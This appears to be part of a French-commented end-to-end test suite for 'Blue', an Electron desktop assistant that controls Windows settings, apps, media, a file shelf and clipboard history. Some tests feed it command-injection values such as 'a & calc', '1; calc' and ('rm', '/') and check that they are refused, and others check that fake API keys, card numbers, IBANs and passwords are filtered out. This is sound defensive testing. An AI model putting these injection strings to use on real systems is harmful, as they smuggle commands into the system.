      chk(/J'ouvre YouTube/.test(ry) && ouvertY.some(u => /youtube\.com/.test(u)) && !etiquette.texte && (etiquette.cache || (etiquette.dit && !/blue|bureau/i.test(etiquette.dit))),
        '« ouve youtube dans mon navigateur » (le verbe à une lettre près, et « dans mon navigateur ») ouvre YouTube ; sous le champ, plus de « Blue · bureau » (le nom de l\'IA seul, quand elle est prête)', { ry: ry.slice(0, 200), ouvertY, etiquette });
      /* « certaines applications se mettent devant Blue » : il se remet devant, toutes les 2 s, sans prendre le focus */
      const d0 = await app.evaluate(() => global.blueEtat.devant || 0); await attendre(4300);
      const devant = await app.evaluate(({ BrowserWindow }, d0) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { plus: (global.blueEtat.devant || 0) - d0, dessus: w.isAlwaysOnTop(), focus: w.isFocused() }; }, d0);
      chk(devant.plus >= 2 && devant.dessus,
        'devant les autres fenêtres « toujours au-dessus » : Blue se remet devant toutes les 2 s, à son niveau le plus haut, sans prendre le focus', devant);
      /* le génie de macOS (le propriétaire : « implémente l'animation de macOS quand une fenêtre s'ouvre comme un voile
         lorsque l'utilisateur clique sur le raccourci du bureau », « uniquement là où ce sera pertinent ») : un raccourci
         cliqué pendant que Blue tourne (une seconde instance) l'ouvre depuis le point cliqué, où est le curseur */
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); }); await attendre(700);
      const wa = await app.evaluate(({ screen }) => screen.getPrimaryDisplay().workArea);
      const icone = { x: wa.x + 80, y: wa.y + wa.height - 60 };
      await app.evaluate((e, p) => { global.blueEtat.curseurSimule = p; global.blueEtat.genies = []; }, icone);
      await app.evaluate(({ app }) => app.emit('second-instance', {}, [], process.cwd()));
      /* (08/12/2026) le génie se dessine sur une toile depuis le 03/12/2026, rangée par rangée : ses rangées se lisent sur le moteur */
      const vu = await page.waitForFunction(() => { const c = document.querySelector('.blue-genie'), g = window.blue.ile.genie && window.blue.ile.genie(); return c ? { toile: c.tagName === 'CANVAS', bandes: g ? g.bandes : 0 } : null; }, null, { polling: 10, timeout: 4000 }).then(h => h.jsonValue()).catch(() => null);
      await page.waitForFunction(() => !document.querySelector('.blue-genie') && window.blue.ile.mode === 'expanded', null, { polling: 50, timeout: 6000 }).catch(() => {});
      const apres = await page.evaluate(() => ({ mode: window.blue.ile.mode, couche: !!document.querySelector('.blue-genie'), opacite: getComputedStyle(document.getElementById('blueIle')).opacity }));
      const envoye = await app.evaluate(({ BrowserWindow }) => { const w = BrowserWindow.getAllWindows().find(x => /page\.html/.test(x.webContents.getURL())); return { genies: global.blueEtat.genies, b: w.getBounds() }; });
      await app.evaluate(() => { global.blueEtat.curseurSimule = null; });
      const d = (envoye.genies || [])[0];
      chk(vu && vu.toile && vu.bandes >= 14 && apres.mode === 'expanded' && !apres.couche && apres.opacite === '1' && d && d.x === icone.x - envoye.b.x && d.y === icone.y - envoye.b.y,
        'le raccourci du bureau cliqué pendant que Blue tourne l\'ouvre avec le génie de macOS : il sort du point cliqué (le curseur, ramené dans la page) comme un voile, puis se pose', { vu, apres, envoye: envoye.genies, icone });
      await page.evaluate(() => window.blue.fermer()); await attendre(600);
    }
    console.log('═══ WINDOWS LUI-MÊME, LA CLÉ COLLÉE, LA RELANCE, L\'ESSENTIEL (LA REVUE DU 02/12/2026)');
    {
      /* windows.cjs seul : winget lu en anglais et en français (ses retours chariot de progression), les pages des
         Paramètres par leurs mots, le menu Démarrer sans ce qui exécute des commandes, les fenêtres par leur processus, des
         commandes validées (une valeur hors bornes, une action inconnue lèvent) */
      const W = require('../bureau/windows.cjs');
      const enW = W.paquetsDe('   - \r   \\ \rName                       Id                         Version\n-------------------------------------------------------------\nVLC media player           VideoLAN.VLC               3.0.24\nJellyfin VLC Bridge        CrySer66.JellyfinVlcBridge 1.21.0\n');
      const frW = W.paquetsDe('Nom                  ID                  Version  Correspondance Source\n----------------------------------------------------------------------\nMozilla Firefox (fr) Mozilla.Firefox.fr  132.0    Tag: browser   winget\n');
      const appsW = W.appsDe(JSON.stringify([{ Name: 'Spotify', AppID: 'SpotifyAB.SpotifyMusic_x!Spotify' }, { Name: 'Windows PowerShell', AppID: 'ps!App' }, { Name: 'Invite de commandes', AppID: 'cmd!App' }, { Name: 'Calculatrice', AppID: 'Microsoft.WindowsCalculator_8wekyb3d8bbwe!App' }]));
      const leve = f => { try { f(); return false; } catch (e) { return true; } };
      chk(enW.map(p => p.id).join() === 'VideoLAN.VLC,CrySer66.JellyfinVlcBridge' && frW[0] && frW[0].id === 'Mozilla.Firefox.fr' && W.parametreDit(' ouvre les parametres du mode avion ').cle === 'mode-avion' && !W.parametreDit(' bonjour ')
        && appsW.map(a => a.nom).join() === 'Spotify,Calculatrice' && W.fenetresNommees(W.fenetresDe(JSON.stringify([{ Id: 100, ProcessName: 'ms-teams', MainWindowTitle: 'Chat' }, { Id: 300, ProcessName: 'electron', MainWindowTitle: 'Blue' }])), 'teams').map(f => f.pid).join() === '100'
        && leve(() => W.commandes('volume', 99)) && leve(() => W.commandes('theme', 'violet')) && leve(() => W.commandes('rm', '/')) && leve(() => W.commandes('installer', 'a & calc')) && !leve(() => W.commandes('installer', 'VideoLAN.VLC')) && W.commandes('theme', 'sombre').every(c => c.cmd === 'reg.exe'),
        'windows.cjs seul : winget lu en anglais et en français, les Paramètres par leurs mots, le menu Démarrer sans PowerShell ni l\'invite de commandes, Teams par son processus, des commandes validées (hors bornes, inconnue ou injectée : refusée)', { enW, frW, appsW });
      /* dans l'application (en essai, rien ne se lance : c'est noté et simulé) */
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(500);
      await app.evaluate(() => { const e = global.blueEtat; e.windows = []; e.theme = 'clair'; e.corbeille = [3, 2400000]; e.startApps = [{ Name: 'Spotify', AppID: 'SpotifyAB.SpotifyMusic_x!Spotify' }, { Name: 'Windows PowerShell', AppID: 'ps!App' }]; e.fenetres = [{ Id: 4242, ProcessName: 'ms-teams', MainWindowTitle: 'Chat | Microsoft Teams' }]; e.paquets = [{ nom: 'VLC media player', id: 'VideoLAN.VLC', version: '3.0.24' }]; e.disques = [{ lecteur: 'C:', libre: 40e9, total: 476e9 }]; });
      const nW = recus.length, etatW = () => app.evaluate(() => ({ theme: global.blueEtat.theme, corbeille: global.blueEtat.corbeille, w: global.blueEtat.windows.slice(), lances: global.blueEtat.lances.slice(-3) }));
      let r = await dire('Mets le mode sombre'); const carteT = /Je passe Windows en mode sombre/.test(r); r = await confirmer();
      const t1 = await etatW(), deja = await dire('Passe Windows en mode sombre');
      chk(carteT && /C'est fait : Windows est en mode sombre/.test(r) && t1.theme === 'sombre' && t1.w.some(x => x[0] === 'theme' && x[1] === 'sombre') && /déjà en mode sombre/.test(deja),
        '« mets le mode sombre » : une carte, puis Windows en mode sombre, relu avant de le dire ; redemandé, « déjà en mode sombre » sans carte', { r, t1, deja });
      r = await dire('Vide la corbeille'); const carteC = /pour de bon/.test(r) && await page.evaluate(() => /3 éléments/.test(([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || '')); r = await confirmer();
      const disque = await dire('Combien d\'espace libre reste-t-il sur mon disque ?');
      chk(carteC && /la corbeille est vide/.test(r) && (await etatW()).corbeille[0] === 0 && /C: : 40,0 Go libres sur 476,0 Go \(8 %\)/.test(disque),
        '« vide la corbeille » : la carte dit ce qu\'elle contient et que c\'est définitif, puis la corbeille relue vide ; l\'espace des disques se lit sans carte', { r, disque });
      r = await dire('Monte le son'); r = await confirmer(); const son = (await etatW()).w.find(x => x[0] === 'volume');
      r = await dire('Ouvre Spotify'); const carteS = /J'ouvre cette application/.test(r); r = await confirmer(); const spot = await etatW();
      const ps = await dire('Ouvre PowerShell'), sansPs = !(await etatW()).w.some(x => x[0] === 'lancer' && /powershell/i.test(x[1]));
      chk(son && son[1] === 5 && carteS && /Spotify s'ouvre/.test(r) && spot.w.some(x => x[0] === 'lancer' && x[1] === 'Spotify') && sansPs,
        '« monte le son » (+10 %, après sa carte) ; « ouvre Spotify », qui n\'est pas dans blue.json, s\'ouvre depuis le menu Démarrer ; PowerShell, jamais', { son, r, spot: spot.w, ps: ps.slice(0, 160) });
      r = await dire('Ferme Teams'); const carteF = await page.evaluate(() => /Chat \| Microsoft Teams/.test(([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || '')); r = await confirmer();
      const ferme = (await etatW()).w.find(x => x[0] === 'fermer');
      r = await dire('Ouvre les paramètres Wi-Fi'); r = await confirmer(); const wifi = (await etatW()).w.find(x => x[0] === 'parametre');
      chk(carteF && /se fermer/.test(await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].map(x => x.textContent).slice(-4).join(' '))) && ferme && ferme[1].join() === 'ms-teams' && wifi && wifi[1] === 'ms-settings:network-wifi',
        '« ferme Teams » : la carte montre sa fenêtre, puis elle est fermée comme par sa croix ; « ouvre les paramètres Wi-Fi » ouvre leur page', { ferme, wifi });
      r = await dire('Installe VLC'); const carteI = await page.evaluate(() => /VideoLAN\.VLC/.test(([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || '')); r = await confirmer();
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /C'est installé : VLC media player/.test(x.textContent)), null, { polling: 100, timeout: 8000 }).catch(() => {});
      const installe = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /C'est installé : VLC media player/.test(x.textContent)));
      /* ce que la personne a écrit, dans ce qui est parti (la demande et les échanges ; la consigne et l'aide parlent de Teams) */
      const demandesW = recus.slice(nW).map(b => { try { const m = (JSON.parse(b).messages || []).filter(x => x.role === 'user'); return m.map(x => String(x.content || '')).join('\n').match(/<demande>[\s\S]*?<\/demande>/g) || []; } catch (e) { return [b]; } }).flat().join('\n');
      /* « C'est lancé » se lit dans le fil : en essai, la fin de l'installation arrive aussitôt après */
      const lance = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /C'est lancé : j'installe VLC media player/.test(x.textContent)));
      chk(carteI && lance && (await etatW()).w.some(x => x[0] === 'installer' && x[1] === 'VideoLAN.VLC') && installe && !/corbeille|mode sombre|Spotify|VLC|Teams|Wi-Fi/i.test(demandesW),
        '« installe VLC » : winget le trouve, la carte le montre, l\'installation se lance, puis sa fin se dit ; la demande d’installation reste locale (les échanges de contexte antérieurs ne sont pas pris pour des demandes envoyées)', { r, installe, demandes: demandesW.slice(0, 300) });
      /* une clé collée : rangée dans ~/.blue (le dossier personnel de l'essai), jamais envoyée à l'IA ; puis la relance qui
         ne prend plus le nom (« un mail de relance poli ») et « que sais-tu faire ? » qui dit l'essentiel */
      const cleE = 'nvapi-' + 'e'.repeat(40), nK = recus.length;
      r = await dire(cleE); const carteK = /Je garde cette clé/.test(r) && await page.evaluate(() => !/e{20}/.test(([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || '')); r = await confirmer();
      const fichierK = path.join(tmp, '.blue', 'ia.cle'), garde = fs.existsSync(fichierK) && fs.readFileSync(fichierK, 'utf8').split('\n')[0] === cleE;
      chk(carteK && /rangée dans le fichier \.blue\/ia\.cle/.test(r) && garde && !recus.slice(nK).some(x => x.includes(cleE)),
        'une clé d\'IA collée dans le champ : une carte qui la montre coupée, puis rangée dans .blue/ia.cle ; elle ne part jamais vers l\'IA', { r, garde });
      try { fs.rmSync(path.join(tmp, '.blue'), { recursive: true, force: true }); } catch (e) { }
      const rel = await dire('Écris un mail de relance poli pour une facture impayée'), sf = await dire('Que sais-tu faire ?'), tout = await dire('Tout ce que tu sais faire');
      const puces = x => (x.match(/^• /gm) || []).length, gestesSf = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')]; return [...(r[r.length - 2] || document).querySelectorAll('.blue-go')].map(b => b.textContent.trim()); });
      chk(!/relance-moi si/i.test(rel) && /Voici l'essentiel/.test(sf) && puces(sf) <= 6 && /régler Windows/.test(sf) && /Tout voir/.test(gestesSf.join()) && /Voici ce que je sais faire ici/.test(tout) && puces(tout) > puces(sf),
        '« un mail de relance poli » n\'est plus pris pour une relance ; « que sais-tu faire ? » dit l\'essentiel (six choses au plus, Windows et la prise de main dedans) avec « Tout voir » ; « tout ce que tu sais faire » dit tout', { rel: rel.slice(0, 120), sf: sf.slice(0, 400), gestesSf, tout: puces(tout) });
      await page.evaluate(() => window.blue.fermer()); await attendre(400);
    }
    console.log('═══ LES ÎLES DE 2026, SUR LE BUREAU (03/12/2026)');
    {
      /* le propriétaire : « je valide toutes tes suggestions ». Sur le bureau : répondre à une carte de partout
         (Ctrl+Alt+O, Ctrl+Alt+N), la tâche en direct (« Étape n · … » et ses secondes dans le halo, « Fait · n étapes »
         dans la bande), le lanceur, ce qui joue et le son d'une seule application, l'étagère, les copies récentes, le
         texte d'une fenêtre, la dictée de Windows, « Rejoindre » dans la bande. En essai : rien n'est pris au système
         (ni raccourci, ni presse-papiers, ni capture, ni son) ; c'est simulé et noté (blueEtat) */
      const Wi = require('../bureau/windows.cjs');
      const etatI = () => app.evaluate(() => { const e = global.blueEtat; return { touches: (e.touchesCarte || []).slice(), w: (e.windows || []).slice(), sons: JSON.parse(JSON.stringify(e.sons || [])), copie: e.copie, ocr: (e.ocr || []).slice(), dictees: e.dictees, reunions: (e.reunions || []).slice(), ouverts: (e.ouverts || []).slice(-3), pastille: e.pilote && e.pilote.pastille }; });
      const routesI = () => page.evaluate(() => (window.__ilesRoutes || []).splice(0));
      await page.evaluate(() => { window.__ilesRoutes = []; document.addEventListener('blue:route', e => window.__ilesRoutes.push(e.detail.outil || e.detail.route)); window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(500);
      /* le menu Démarrer simulé (le lanceur le garde dix minutes, dès sa première lecture) */
      await app.evaluate(() => { global.blueEtat.startApps = [{ Name: 'Spotify', AppID: 'SpotifyAB.SpotifyMusic_x!Spotify' }, { Name: 'Windows PowerShell', AppID: 'ps!App' }]; });
      fs.writeFileSync(path.join(docs, 'rapport-iles.docx'), 'x');
      const nI = recus.length;
      /* windows.cjs et copies.cjs seuls : la session média et les sessions audio lues (une ligne par processus, jamais Blue),
         les commandes validées, le texte de l'OCR ; ce qui a été copié, sans ses secrets, dix au plus */
      try {
        const Co = require('../bureau/copies.cjs');
        const med = Wi.mediaDe(JSON.stringify([{ app: '5319275A.WhatsAppDesktop_cv1g1gvanyjgm!App', titre: '(3) WhatsApp', etat: 'Paused', courante: false }, { app: 'Spotify.exe', titre: 'Lumière', artiste: 'Lumo', etat: 'Playing', courante: true }]));
        const so = Wi.sonsDe(JSON.stringify([{ pid: 100, processus: 'ms-teams', volume: 80 }, { pid: 100, processus: 'ms-teams', volume: 60, muet: true }, { pid: 300, processus: 'electron', volume: 100 }, { pid: 200, processus: 'msedge', volume: 100 }]));
        const leve = fn => { try { fn(); return false; } catch (e) { return true; } };
        const l = Co.nouvelles(); for (let i = 0; i < 12; i++) l.voir('texte ' + i); l.voir('texte 5'); l.voir('sk-' + 'a'.repeat(30));
        chk(med[0].app === 'Spotify' && med[0].etat === 'lecture' && med[1].app === 'WhatsApp' && so.length === 2 && so[0].volume === 80 && so[0].muet === false && Wi.sonsNommes(so, 'navigateur').map(s => s.pid).join() === '200'
          && leve(() => Wi.commandesIles('media', 'eteindre')) && leve(() => Wi.commandesIles('son', { pids: [], volume: 20 })) && leve(() => Wi.commandesIles('son', { pids: [200], volume: 150 })) && leve(() => Wi.commandesIles('son', { pids: ['1; calc'], muet: true })) && /keybd_event\(0x5B/.test(Wi.commandesIles('dicter')[0].args.join(' '))
          && Wi.texteOcr('  Ligne une \r\n\n deux ') === 'Ligne une\ndeux'
          && Co.refus('sk-' + 'x'.repeat(30)) === 'cle' && Co.refus('4111 1111 1111 1111') === 'carte' && Co.refus('FR76 3000 6000 0112 3456 7890 189') === 'iban' && Co.refus('Tr0ub4dor&3x') === 'mot de passe' && !Co.refus('Le budget est validé') && !Co.refus('https://exemple.fr/a1?x=2') && !Co.refus('paul@exemple.fr')
          && l.liste().length === 10 && l.liste()[0].texte === 'texte 5' && !l.liste().some(x => /^sk-/.test(x.texte)),
          'windows.cjs et copies.cjs seuls : la session média (Spotify d\'abord, WhatsApp nommé), les sessions audio (une par processus, jamais Blue), des commandes validées (une touche inconnue, un volume hors bornes, un numéro forgé : refusés), l\'OCR en lignes ; les copies sans clé, carte, IBAN ni mot de passe, dix au plus', { med, so, liste: l.liste().map(x => x.texte) });
      } catch (e) { chk(false, 'windows.cjs et copies.cjs seuls : ' + String(e && e.message || e).slice(0, 160)); }

      /* (1) une carte se répond de partout : Ctrl+Alt+O et Ctrl+Alt+N, pris le temps qu'elle attend, rendus ensuite */
      {
        const avantT = (await etatI()).touches;
        await dire('Crée un fichier iles-oui.txt avec bonjour');
        await page.waitForFunction(() => window.blueBureau && window.blueBureau.carteAttend && window.blueBureau.carteAttend(), null, { timeout: 4000, polling: 100 }).catch(() => {});
        await attendre(300);
        const prises = (await etatI()).touches, oui = await app.evaluate(() => typeof global.blueEtat.toucheCarte === 'function' && global.blueEtat.toucheCarte('oui'));
        await page.waitForFunction(() => /C'est fait/.test(([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), null, { timeout: 6000, polling: 100 }).catch(() => {});
        await attendre(900);
        const rendues = (await etatI()).touches, cree = fs.existsSync(path.join(docs, 'iles-oui.txt'));
        await dire('Crée un fichier iles-non.txt avec non'); await attendre(700);
        const non = await app.evaluate(() => typeof global.blueEtat.toucheCarte === 'function' && global.blueEtat.toucheCarte('non'));
        await attendre(1500);
        const sansCarte = await app.evaluate(() => typeof global.blueEtat.toucheCarte === 'function' ? global.blueEtat.toucheCarte('oui') : 'absent');
        chk(avantT.length === 0 && prises.join() === 'CommandOrControl+Alt+O,CommandOrControl+Alt+N' && oui === true && cree && rendues.length === 0 && non === true && !fs.existsSync(path.join(docs, 'iles-non.txt')) && sansCarte === false,
          'une carte se répond de partout : Ctrl+Alt+O et Ctrl+Alt+N sont pris tant qu\'elle attend (oui : le fichier est créé ; non : rien), puis rendus aux autres applications', { avantT, prises, oui, cree, rendues, non, sansCarte });
      }

      /* (2) la tâche en direct : « Étape 1 · attend votre accord » et ses secondes dans le halo ; Ctrl+Alt+N refuse
         l'accord demandé pendant le pilotage ; à la fin, « Fait · 1 étape » dans la bande. La capture d'écran est
         remplacée par une image blanche (rien de l'écran ne se lit), les entrées sont notées */
      {
        const fo = await fauxOuvert(tour => tour === 0 ? [appelO('i1', 'cliquer', { x: 500, y: 500 })] : tour === 1 ? [appelO('i2', 'taper', { texte: 'voir https://exemple.org/page' })] : [appelO('i3', 'terminer', { resume: 'J\'ai cliqué dans le champ.' })]);
        fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(path.join(tmp, '.blue', 'ia.cle'), 'nvapi-essai-iles-secret\n');
        reglage({ pilote: { service: 'nvidia', url: fo.url, modele: 'nvidia/essai-iles' } });
        const remplacee = await app.evaluate(({ desktopCapturer, nativeImage }) => {
          const fausse = async o => { const w = Math.max(1, (o && o.thumbnailSize && o.thumbnailSize.width) || 64), h = Math.max(1, (o && o.thumbnailSize && o.thumbnailSize.height) || 40); return [{ id: 'screen:0:0', name: 'Écran', display_id: '', thumbnail: nativeImage.createFromBitmap(Buffer.alloc(w * h * 4, 255), { width: w, height: h }) }]; };
          global.__ilesSources = desktopCapturer.getSources;
          try { desktopCapturer.getSources = fausse; } catch (e) { }
          if (desktopCapturer.getSources !== fausse) Object.defineProperty(desktopCapturer, 'getSources', { value: fausse, configurable: true, writable: true });
          return desktopCapturer.getSources === fausse;
        });
        /* le lanceur, avec la prise de main possible : « Le faire à ma place » en dernier */
        const mainS = await page.evaluate(async () => { try { return (await window.blueBureau.suggerer('ouvre le menu des polices')).pop(); } catch (e) { return 'absent'; } });
        const nR = (await reps()).length;
        const carteP = await dire('Prends la main et écris un mot dans le champ'); await confirmer();
        await app.evaluate(() => new Promise(ok => { const t0 = Date.now(), v = () => (global.blueEtat.touchesCarte || []).length || Date.now() - t0 > 15000 ? ok() : setTimeout(v, 100); v(); }));
        await attendre(1300);
        const pendant = await etatI();
        const nonP = await app.evaluate(() => typeof global.blueEtat.toucheCarte === 'function' && global.blueEtat.toucheCarte('non'));
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Pour cette tâche/.test(x.textContent)) && !window.blue.ile.engine.parle, nR, { timeout: 25000, polling: 150 }).catch(() => {});
        await attendre(500);
        const fin = (await reps()).slice(nR).filter(x => /Pour cette tâche/.test(x)).pop() || '';
        const bandeP = await page.evaluate(() => { try { return window.blueBureau.bande().pilote || null; } catch (e) { return 'absent'; } });
        const apres = await etatI(), refusee = fo.requetes.some(q => JSON.stringify(q.corps.messages || []).includes('voir https://exemple.org/page') && /refus|Non jou/i.test(JSON.stringify((q.corps.messages || []).filter(m => m.role === 'tool'))));
        await app.evaluate(({ desktopCapturer }) => { if (global.__ilesSources) Object.defineProperty(desktopCapturer, 'getSources', { value: global.__ilesSources, configurable: true, writable: true }); });
        fo.fermer(); try { fs.unlinkSync(path.join(tmp, '.blue', 'ia.cle')); } catch (e) { } reglage();
        chk(pendant.pastille && pendant.pastille.quoi === 'Étape 1 · attend votre accord' && /^\d+ s$/.test(pendant.pastille.temps) && pendant.touches.length === 2 && nonP === true && refusee
          && /J'ai cliqué dans le champ/.test(fin) && bandeP && bandeP.texte === 'Fait · 1 étape' && apres.touches.length === 0
          && mainS && mainS.icone === 'main' && mainS.demander === 'Prends la main et ouvre le menu des polices',
          'la tâche en direct : la pastille du halo dit « Étape 1 · attend votre accord » et les secondes ; Ctrl+Alt+N refuse l\'accord demandé (l\'adresse n\'est pas tapée) ; la fin met « Fait · 1 étape » dans la bande ; le lanceur propose « Le faire à ma place » quand la prise de main est possible', { remplacee, carteP: carteP.slice(0, 80), requetes: fo.requetes.length, dits: (await reps()).slice(nR).map(x => x.slice(0, 120)), pastille: pendant.pastille, touches: pendant.touches, nonP, refusee, fin: fin.slice(0, 160), bandeP, apres: apres.touches, mainS });
      }

      /* (3) le lanceur : une application du menu Démarrer (jamais PowerShell), un fichier permis par son nom, une page des
         Paramètres, une action de Windows ; chaque proposition est une demande, que l'outil reprend avec sa carte */
      {
        const sug = q => page.evaluate(async q => { try { return await window.blueBureau.suggerer(q); } catch (e) { return 'absent'; } }, q);
        await sug('spo'); await attendre(1500);
        const s1 = await sug('spo'), s2 = await sug('rapport-il'), s3 = await sug('wifi'), s4 = await sug('mode sombre'), s5 = await sug('powershell');
        const ok3 = Array.isArray(s3) && s3.find(x => x.icone === 'reglage');
        let carteL = '';
        if (Array.isArray(s1) && s1[0]) { const n = (await reps()).length; await page.evaluate(d => window.blue.demander(d), s1[0].demander); await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !window.blue.ile.engine.parle, n, { timeout: 8000, polling: 100 }).catch(() => {}); await attendre(400); carteL = ((await reps()).pop() || ''); await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (b) b.click(); }); await attendre(800); }
        chk(Array.isArray(s1) && s1[0] && s1[0].libelle === 'Spotify' && s1[0].icone === 'app' && s1[0].demander === 'Ouvre Spotify' && /J'ouvre cette application/.test(carteL)
          && Array.isArray(s2) && s2.some(x => x.icone === 'fichier' && x.demander === 'Ouvre « rapport-iles.docx »') && ok3 && /^Ouvre les paramètres /.test(ok3.demander)
          && Array.isArray(s4) && s4.some(x => x.icone === 'action' && x.demander === 'Mets le mode sombre') && Array.isArray(s5) && !s5.some(x => /PowerShell/.test(x.libelle)),
          'le lanceur : « spo » propose Spotify (sa demande pose la carte de l\'outil de Windows), « rapport-il » le fichier, « wifi » sa page des Paramètres, « mode sombre » l\'action ; jamais PowerShell', { s1, s2, s3, s4, s5, carteL: carteL.slice(0, 80) });
      }

      /* (4) ce qui joue, ses touches (sans carte), et le son d'une seule application (après sa carte, relu) */
      {
        await app.evaluate(() => { const e = global.blueEtat; e.windows = []; e.media = [{ app: 'Spotify.exe', titre: 'Lumière', artiste: 'Lumo', etat: 'Playing', courante: true, suite: ['Deuxième titre'] }]; e.sons = [{ pid: 4242, processus: 'ms-teams', titre: 'Teams', volume: 80, muet: false }, { pid: 5151, processus: 'msedge', titre: '', volume: 100, muet: false }, { pid: 6161, processus: 'Spotify', titre: 'Spotify', volume: 70, muet: false }]; });
        await routesI();
        const joue = await dire('Qu\'est-ce qui joue ?'), pause = await dire('Mets en pause'), suiv = await dire('Musique suivante');
        let r = await dire('Baisse le son de Teams'); const carteT = r; r = await confirmer(); const teams = r;
        r = await dire('Coupe le navigateur'); const carteN = r; r = await confirmer(); const nav = r;
        const zoom = await dire('Baisse le son de Zoom'), e4 = await etatI(), routes = await routesI();
        const vol = p => (e4.sons.find(s => s.pid === p) || {});
        chk(/En ce moment : « Lumière » de Lumo, dans Spotify \(en lecture\)\./.test(joue) && /C'est en pause : « Lumière »/.test(pause) && /Suivante : « Deuxième titre »/.test(suiv)
          && /Je règle le son de Teams à 60 %/.test(carteT) && /Teams est à 60 %/.test(teams) && vol(4242).volume === 60 && vol(6161).volume === 70 && /Je coupe le son du navigateur/.test(carteN) && /le navigateur est coupé/.test(nav) && vol(5151).muet === true
          && /Je n'entends pas Zoom/.test(zoom) && e4.w.some(x => x[0] === 'media' && x[1] === 'bascule') && e4.w.some(x => x[0] === 'son' && x[1].join() === 'ms-teams' && x[2] === 60) && routes.filter(x => x === 'media').length >= 6 && recus.length === nI,
          '« qu\'est-ce qui joue ? » le dit ; « mets en pause » et « musique suivante » jouent la touche et relisent ; « baisse le son de Teams » (après sa carte : Teams seul, relu à 60 %), « coupe le navigateur » ; Zoom sans son se dit ; rien ne part', { joue, pause, suiv, carteT: carteT.slice(0, 120), teams, carteN: carteN.slice(0, 120), nav, zoom, w: e4.w, routes });
      }

      /* (5) l'étagère : les derniers fichiers déposés (leur chemin, jamais leur contenu) ; ranger une copie de l'un d'eux,
         après sa carte ; « vide l'étagère » */
      {
        const dehors = path.join(tmp, 'Telechargements'); fs.mkdirSync(dehors, { recursive: true });
        fs.writeFileSync(path.join(dehors, 'devis-iles.docx'), 'contenu-secret-iles'); fs.writeFileSync(path.join(docs, 'notes-iles.md'), '# Notes');
        await page.evaluate(() => { if (!document.getElementById('ilesFichier')) { const i = document.createElement('input'); i.type = 'file'; i.id = 'ilesFichier'; i.hidden = true; document.body.appendChild(i); } });
        const deposeE = async p => { await page.setInputFiles('#ilesFichier', p); await page.evaluate(async () => { const f = document.getElementById('ilesFichier').files[0], i = window.blue.ile; i.swallow(f, 400, 300); const t0 = performance.now(); while (i.view !== 'choose' && performance.now() - t0 < 8000) await new Promise(r => setTimeout(r, 100)); i.discardDrop(); await new Promise(r => setTimeout(r, 300)); }); };
        await deposeE(path.join(dehors, 'devis-iles.docx')); await deposeE(path.join(docs, 'notes-iles.md'));
        await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(600);
        const liste = await dire('Mon étagère');
        /* (03/12/2026, « une mise en forme plus sobre pour la pièce jointe ») des pièces jointes : leur nom et leur dossier en
           gris ; les gestes sont dans leur menu « … » (la partie du panneau des réglages les essaie) */
        const gE = await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return r ? [...r.querySelectorAll('.blue-fichiers .blue-fichier')].map(p => p.dataset.nom + ' · ' + ((p.querySelector('small') || {}).textContent || '') + (p.querySelector('.blue-fichier-plus') ? ' · …' : '')) : []; });
        let r = await dire('Range « devis-iles.docx » de l\'étagère'); const carteE = r; r = await confirmer();
        const devis = (() => { try { const d = path.join(docs, 'Devis'); return fs.readdirSync(d).flatMap(m => fs.readdirSync(path.join(d, m))); } catch (e) { return []; } })();
        let json = null; try { json = fs.readFileSync(path.join(donnees, 'etagere.json'), 'utf8'); } catch (e) { }
        const vide = await dire('Vide l\'étagère'), apresVide = await dire('Mon étagère');
        chk(/^Sur l'étagère, le plus récent d'abord \(2 fichiers\)\./.test(liste) && gE.length === 2 && /^notes-iles\.md · Texte · .*Documents · …$/.test(gE[0]) && /^devis-iles\.docx · Word · .*Telechargements · …$/.test(gE[1])
          && /Je garde une copie de « devis-iles\.docx » dans « Devis/.test(carteE) && devis.some(x => /devis-iles\.docx$/.test(x)) && fs.existsSync(path.join(dehors, 'devis-iles.docx'))
          && json !== null && !/contenu-secret-iles/.test(json) && /L'étagère est vide/.test(vide) && /L'étagère est vide : déposez/.test(apresVide) && recus.length === nI,
          'l\'étagère : les fichiers déposés, le plus récent d\'abord, en pièces jointes sobres (leur type, leur dossier ; le reste dans « … ») ; « range … de l\'étagère » en garde une copie datée dans « Devis », après sa carte, l\'original intact ; leur contenu n\'est pas gardé ; « vide l\'étagère »', { liste, gE, carteE: carteE.slice(0, 100), devis, vide });
      }

      /* (6) les copies récentes : le presse-papiers regardé chaque seconde (en essai, blueEtat.presseVue en tient lieu),
         sans ce qui ressemble à un secret ; « Recopier » le remet ; rien sur le disque, rien vers l'IA */
      {
        for (const t of ['Le budget est validé', 'sk-' + 'b'.repeat(32), 'Tr0ub4dor&3x', 'Rendez-vous à la gare']) { await app.evaluate((e, t) => { global.blueEtat.presseVue = t; }, t); await attendre(1300); }
        const liste = await dire('Qu\'ai-je copié récemment ?');
        await page.evaluate(() => { const r = [...document.querySelectorAll('#blueIle .blue-rep')].pop(), b = r ? [...r.querySelectorAll('button')].filter(x => (x.dataset.l || x.textContent || '').trim() === 'Recopier') : []; if (b[1]) b[1].click(); });
